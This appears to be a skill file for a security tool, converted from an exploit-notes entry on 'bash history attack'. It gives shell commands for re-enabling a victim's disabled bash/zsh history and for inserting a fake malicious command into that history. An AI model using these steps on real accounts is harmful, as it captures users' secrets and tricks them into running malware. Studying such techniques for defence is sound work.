---
id: challenge-bash-history-attack-49df69
name: bash history attack
description: .bash_history is commonly in user’s home directory. In order not to store the bash history, users can link /dev/null with this file as below.
category: pwn
triggers: [bash history attack, general, unknown, bash, history, attack]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-8b73d6c61be5
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# bash history attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-8b73d6c61be5.json` (`TECH-AA4D0861561928E3`)
**Source validation:** `imported`

## When to use

- bash history attack
- general
- Unknown

## Steps

### 1. Bash History Unveiling

.bash_history is commonly in user’s home directory. In order not to store the bash history, users can link /dev/null with this file as below.

```bash
# If victim uses bash...
ln -sf /dev/null ~/.bash_history

# If victim users zsh...
ln -sf /dev/null ~/.zsh_history
```

### 2. Exploitation

If attackers can login as victim user, they can unlink /dev/null then allow the bash history to be stored. If HISTFILE variable does not appear in .bashrc or .profile, attackers can add this line in the file to store the bash history. After rebooting the machine, the bash history will be stored in .bash_history file and attackers can see the history when logged in again. It may extract sensitive information.

```bash
# If victim uses bash...
unlink ~/.bash_history ; touch ~/.bash_history
echo "HISTFILE=~/.bash_history" >> ~/.bashrc

# If victim uses zsh...
unlink ~/.zsh_history ; touch ~/.zsh_history
echo "HISTFILE=~/.zsh_history" >> ~/.zshrc
```

### 3. False Information Inserting

Attackers can easily insert arbitrary content into .bash_history as follow. When victim see the content of the bash_history, malicious command may be executed by the victim’s misunderstanding.

```bash
# Assume `malicious` is exactly malicious binary.
echo "~/malicious" >> ~/.bash_history
```

## Placeholders to review

`HISTFILE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
